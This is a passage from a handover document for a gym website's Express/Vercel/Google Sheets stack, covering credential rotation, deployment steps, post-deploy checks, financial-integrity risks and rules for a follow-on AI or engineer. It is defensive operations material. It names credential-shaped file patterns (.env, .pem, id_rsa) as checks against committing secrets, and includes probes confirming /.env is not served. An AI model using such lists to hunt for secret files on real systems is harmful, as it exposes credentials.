If anything looks wrong: rename the new spreadsheet or repoint `GOOGLE_SHEETS_SPREADSHEET_ID` at the copy from 51.1 and redeploy with that value. Because the migration only appends header cells, a data rollback is not required; reverting the header is enough.

### 51.6 Credential rotation (never printed, never committed)

1. Generate a new admin password locally and feed it to `npm run admin:reset-password` (it hashes with bcrypt, bumps `sessionVersion`, clears `lockedUntil`, and never echoes the value).
2. Generate a new `SESSION_SECRET` with at least 32 random characters and set it in the Vercel project for Production (and Preview if previews should hold sessions).
3. Rotate the Google service-account key in Google Cloud, download the new JSON, replace `server/config/google-service-account.json` locally, and update `GOOGLE_PRIVATE_KEY` in Vercel.
4. Rotate the Gmail app password / Resend key if either was ever shared.
5. Because `sessionVersion` changed, every existing session is invalid — that is intended.

### 51.7 Deployment sequence

```
0. npm ci && npm test && npm run build && npm run verify:dist     (all must pass)
1. migrate dry run → backup → apply → verify section 51.4
2. rotate the admin password and SESSION_SECRET (51.6)
3. commit + push is a human decision; Vercel builds from the push
4. post-deploy checks (51.8)
```

Nothing in this repository performs steps 1–3 automatically, and no agent should.

### 51.8 Post-deployment checks

| Check | Expected |
| :--- | :--- |
| `GET /api/health` | `200`, `status: healthy`, database provider reported |
| `GET /admin/dashboard.html` without a cookie | `302` → `/admin/login.html` |
| `GET /admin/login.html` | `200` |
| Sign in with the new password | `200`, dashboard renders, no console errors |
| Any admin button (e.g. Add Member) | Opens — if it does not, the CSP lost `script-src-attr` |
| `GET /server/server.js`, `/api/index.js`, `/.env` | `404` (the allow-list build never publishes them) |
| `GET /gallery.html` network tab | Images served as `image/webp` |
| Sign out, then press Back | Redirected to the login page |

---

## 52. Deployment output verification (measured)

`npm run build` produces `dist/` from an explicit allow-list; `npm run verify:dist` re-checks it and exits non-zero on any violation. `npm run verify:tracked` fails if Git tracks a credential-shaped path (`.env*`, `*.pem`, `service-account*`, `id_rsa`), while allowing `*.example` templates.

Last measured run: **28 files, 3 157.8 KB**. Published: `index.html`, `about.html`, `facilities.html`, `gallery.html`, `membership.html`, `contact.html`, `404.html`, `robots.txt`, `sitemap.xml`, plus `css/`, `js/` and `assets/`. Not published, by construction: `server/`, `api/`, `admin/`, `scripts/`, `tests/`, `data/`, `audit/`, `screenshots/`, `backup_pre_migration/`, `.env*`, `*.md`, `package*.json`, `vercel.json`, `*.log`.

Admin pages are deliberately absent from `dist/`: `vercel.json` rewrites `/admin/(.*)` to `/api/index.js`, and `functions["api/index.js"].includeFiles: "admin/**"` makes those files available to the function, which serves them only after the session and state checks.

A green build is **not** evidence of a working deployment. The evidence for the function path is the browser sweep, which runs the same Express app (routing, auth, CSP, controllers) that the function runs.

---

## 53. Financial integrity — guaranteed, mitigated, not guaranteed

| Risk | Mitigation in the tree | Residual |
| :--- | :--- | :--- |
| Two payments for the same member at once | Per-member in-flight guard, receipt written first, member balance recomputed from the ledger | A second instance can interleave; the ledger still wins on the next read |
| Duplicate receipt / member / plan ids | Id allocation moved **inside** the per-sheet write queue (`data.id → memberId → generateUniqueId`) | Two instances can still generate the same id in the same instant; recovery is `repairIdCollision` |
| Double-submitted payment | `PAYMENTS_IN_FLIGHT` keyed by idempotency reference (or member+amount); duplicate renewal reference returns `409 DUPLICATE_RENEWAL` | A retry after the first request has finished and been forgotten is a new logical payment |
| Partial write (receipt stored, balance not updated) | Receipt first, then reconciliation; on failure the receipt is compensating-deleted and the client gets `503`/500 with a code | If the compensating delete itself fails, an orphan receipt remains and is visible in Receipts |
| Stale financial reads | Money paths read with `{ fresh: true }`, bypassing the sheet cache | A decrypt/parse of the whole sheet is a read, not a lock |
| Overpayment | `advanceCreditGained` is persisted to `Members.advanceCredit` | Requires the migration in §51 |
| Ledger vs stored balance disagreement | `reconcileFromLedger` recomputes `paidAmount`, `pendingAmount`, `feeStatus` from the Payments rows | Only runs when a payment is written; a manual sheet edit can drift until the next payment |
| Negative or absurd amounts | `MAX_PAYMENT = 500000`, `MAX_FEE = 1000000`, `OVERPAYMENT_NOT_PERMITTED` where credit is not allowed | Rule change is an owner decision |
| Deleted payment cannot be audited | **Not solved** — deletion is final. Owner decision 4 in §20.1 | — |

There are **no transactions, no row locks and no cross-instance mutex**: Google Sheets cannot provide them. Claims in this document are limited to what the code can actually enforce on a single instance plus what the ledger recomputation repairs afterwards.

---

## 54. Assets and measured performance

Only three real images ship, all referenced by `gallery.html` (and the `og:image` meta tag).

| File | Before | After (WebP q82) |
| :--- | ---: | ---: |
| `facility_cardio_suite` | 781.0 KB | 100.0 KB (−87.2 %) |
| `facility_heavy_weights` | 899.9 KB | 158.6 KB (−82.4 %) |
| `hero_gym_studio` | 811.6 KB | 109.9 KB (−86.5 %) |
| **Total** | **2 492.5 KB** | **368.5 KB (−85.2 %)** |

`gallery.html` emits `<picture><source srcset="…webp" type="image/webp"><img src="…png">` for both the grid and the lightbox, so browsers take the WebP and anything else falls back to the PNG. Tiles keep `width`/`height` (no layout shift), `loading="lazy"` and `decoding="async"`. The dominant payload is therefore ~370 KB of imagery instead of ~2.4 MB.

Regenerating is a one-off: `sharp` is **not** a project dependency (`npm ci` will not install it). Install it temporarily, convert, then remove it; do not add it to `package.json` without deciding to make image processing part of the build.

---

## 55. Instructions for the next AI or engineer

Read order: this file → `audit/IMPLEMENTATION_TRACKER.md` → `audit/FINAL_VERIFICATION_REPORT.md` → `audit/00`–`audit/09` (historical evidence) → the code. Everything in `audit/archive/` is superseded prose and must not be treated as current.

Before changing anything:

```bash
npm ci && npm test                 # 54 must pass
npm run verify:tracked              # no credential file may be tracked by Git
node scripts/run-browser-tests.js --quiet   # 143 must pass
npm run build && npm run verify:dist        # 28 files, allow-list OK
```

Rules that were established the hard way:

1. **Do not weaken a control to make a test pass.** The CSP regression is the cautionary tale: `script-src-attr 'none'` looked like a hardening win and silently disabled the entire admin UI.
2. **Never print, commit or log a credential.** The admin password and `SESSION_SECRET` are owner actions (§51.6).
3. **Do not deploy, push, rotate credentials or touch production data** without an explicit instruction; the migration is dry-run by default for a reason.
4. **Do not add attendance, WhatsApp or SMS** without an owner decision.
5. **Do not claim production readiness from a green build.** Cite the command and its output.
6. Money paths must read with `{ fresh: true }`, allocate ids through the DB service (never in the controller) and write the receipt before reconciling the member.
7. Every new endpoint that mutates state needs: an origin-guarded unsafe method, a body allow-list, a durable duplicate/idempotency check where money is involved, and a test.
8. Keep this file as the only document in the repository root. Archive, do not accumulate.

